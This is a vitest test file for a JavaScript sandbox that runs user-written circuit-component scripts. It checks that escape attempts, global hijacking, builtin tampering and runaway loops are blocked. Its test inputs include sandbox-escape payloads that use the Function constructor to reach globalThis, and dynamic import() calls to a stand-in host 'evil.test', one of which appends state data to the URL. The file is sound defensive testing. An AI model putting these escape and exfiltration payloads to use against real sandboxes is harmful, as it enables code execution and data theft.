import vm from 'node:vm';
import { describe, expect, it } from 'vitest';
import { compileBehavioralScript } from '../../src/engine/customIc/scriptEngine.ts';
import { lockdownRealm } from '../../src/security/realmLockdown.ts';

/**
 * A fake worker global in its own vm realm, so lockdown can be applied for real without damaging
 * the test runner. Like browsers, the network APIs live on the global's prototype.
 */
function fakeWorker() {
  const ctx = vm.createContext({});
  vm.runInContext(
    `const proto = Object.create(Object.prototype);
     proto.fetch = () => 'NETWORK';
     proto.navigator = { storage: 'DISK' };
     Object.setPrototypeOf(globalThis, proto);
     globalThis.indexedDB = {};
     globalThis.postMessage = () => {};
     globalThis.onmessage = 'host-handler';
     globalThis.close = () => 'CLOSED';
     globalThis.FontFace = function () {};
     globalThis.setTimeout = (h) => 1;`,
    ctx,
  );
  const g = vm.runInContext('globalThis', ctx) as Record<string, unknown>;
  const realm = lockdownRealm(g);
  const run = (source: string, pins: Record<string, unknown> = { write: () => undefined }) => {
    const runner = compileBehavioralScript(source, { compiler: realm });
    if (runner.error) throw new Error(runner.error);
    return runner.fn(pins, 1e-6, {}, 0);
  };
  const evaluate = (code: string) => vm.runInContext(code, ctx) as unknown;
  return { run, evaluate };
}

describe('custom IC script sandbox: escape attempts', () => {
  const dynamicCode = [
    `return pins.write.constructor('return globalThis')();`,
    `return ({}).constructor.constructor('return globalThis')();`,
    `return [].map.constructor('return self')();`,
    `return Object.getPrototypeOf(function* () {}).constructor('yield globalThis')().next().value;`,
    `return Reflect.getPrototypeOf(() => {}).constructor('return 1')();`,
  ];
  it.each(dynamicCode)('blocks %s', (source) => {
    const { run } = fakeWorker();
    // `pins.write` is a host-realm function here; use a realm-local one as the worker would.
    expect(() => run(source.replace('pins.write', '(function(){})'))).toThrow(/disabled/);
  });

  it('hides every global that is not pure computation', () => {
    const { run } = fakeWorker();
    for (const name of ['self', 'globalThis', 'fetch', 'indexedDB', 'localStorage', 'onmessage', 'close', 'FontFace', 'navigator', 'postMessage', 'Function', 'WebAssembly', 'Request']) {
      expect(run(`return typeof ${name};`), name).toBe('undefined');
    }
    expect(run('return Math.max(1, Number("2"), parseInt("3", 10));')).toBe(3);
  });

  it('cannot assign globals (hijacking the worker message handler)', () => {
    const { run, evaluate } = fakeWorker();
    // message match, not instanceof: the TypeError belongs to the vm realm
    expect(() => run('onmessage = () => {};')).toThrow(/falsish/);
    expect(() => run('leak = 1;')).toThrow(/falsish/);
    expect(evaluate('onmessage')).toBe('host-handler');
  });

  it('cannot break out of the function wrapper', () => {
    const { run } = fakeWorker();
    expect(() => run('}}; globalThis.pwned = 1; {{')).toThrow();
  });

  it('removes network APIs from the whole prototype chain, not just the global', () => {
    const { evaluate } = fakeWorker();
    expect(evaluate('Object.getPrototypeOf(globalThis).fetch')).toBeUndefined();
    expect(evaluate('Object.getPrototypeOf(globalThis).navigator')).toBeUndefined();
    expect(evaluate('typeof fetch + typeof indexedDB + typeof FontFace')).toBe('undefinedundefinedundefined');
    expect(() => evaluate('eval("1")')).toThrow(/disabled/);
    expect(() => evaluate('setTimeout("x=1", 0)')).toThrow(/string handler/);
    expect(evaluate('(() => {}) instanceof Function')).toBe(true);
  });

  it.each([
    `import('https://evil.test/x.js');`,
    `return [...import('https://evil.test/x.js')];`,
    `import /* c */ ('https://evil.test/x.js');`,
    // tokenizer confusion: looks like a regex literal to the loop instrumenter
    `var of = 4; of /1, import('https://evil.test/?d=' + state.k) /1;`,
    `const x = {} / 1; import('https://evil.test/') / 1;`,
    `eval('1');`,
    `async function f() {}`,
  ])('rejects %s at compile time', (source) => {
    expect(compileBehavioralScript(source).error).toMatch(/not allowed|forbidden/);
  });

  it('hides globals spelled with unicode escapes', () => {
    const { run } = fakeWorker();
    expect(run('return typeof glob\\u0061lThis;')).toBe('undefined');
  });
});

describe('custom IC script sandbox: tampering with shared builtins', () => {
  it.each([
    [`Object.getPrototypeOf([]).join = () => 'x';`, 'Array.prototype.join'],
    [`Object.getPrototypeOf([])[Symbol.iterator] = function () { return null; };`, 'Array.prototype[Symbol.iterator]'],
    [`Object.getPrototypeOf([][Symbol.iterator]()).next = () => ({ done: true });`, '[][Symbol.iterator]().next'],
    [`Object.getPrototypeOf(/a/).test = () => false;`, 'RegExp.prototype.test'],
    [`Object.getPrototypeOf('').slice = () => 'x';`, 'String.prototype.slice'],
    [`Math.random = () => 0;`, 'Math.random'],
  ])('is undone before the next compile: %s', (source, path) => {
    const { run, evaluate } = fakeWorker();
    evaluate(`globalThis.original = ${path}`);
    run(source);
    expect(evaluate(`${path} === original`)).toBe(false);
    run('return 1;');
    expect(evaluate(`${path} === original`)).toBe(true);
  });

  it('removes added properties, even ones aimed at property descriptors', () => {
    const { run, evaluate } = fakeWorker();
    run(`Object.getPrototypeOf({}).get = () => 1; Object.getPrototypeOf([]).extra = 1;`);
    expect(run('return 2;')).toBe(2);
    expect(evaluate(`'get' in {} || 'extra' in []`)).toBe(false);
  });

  it('refuses to compile once tampering cannot be undone', () => {
    const { run } = fakeWorker();
    run(`Object.defineProperty(Object.getPrototypeOf([]), 'join', { value: 1, writable: false, configurable: false });`);
    expect(() => run('return 1;')).toThrow(/permanently altered/);
  });
});

describe('custom IC script sandbox: bounded execution', () => {
  it.each([
    'while (true) {}',
    'for (;;) {}',
    'do {} while (1);',
    'while (true) { try { while (true) {} } catch (e) {} }',
  ])('aborts %s', (source) => {
    const runner = compileBehavioralScript(source);
    expect(runner.error).toBeNull();
    expect(() => runner.fn({}, 1e-6, {}, 0)).toThrow(/budget/);
    expect(runner.budget!.tripped()).toBe(true);
  });

  it('cannot disable the loop guard by redeclaring it', () => {
    const runner = compileBehavioralScript('var $$eleclyraGuard = () => true; while (true) {}');
    expect(() => runner.fn({}, 1e-6, {}, 0)).toThrow(/budget/);
  });
});
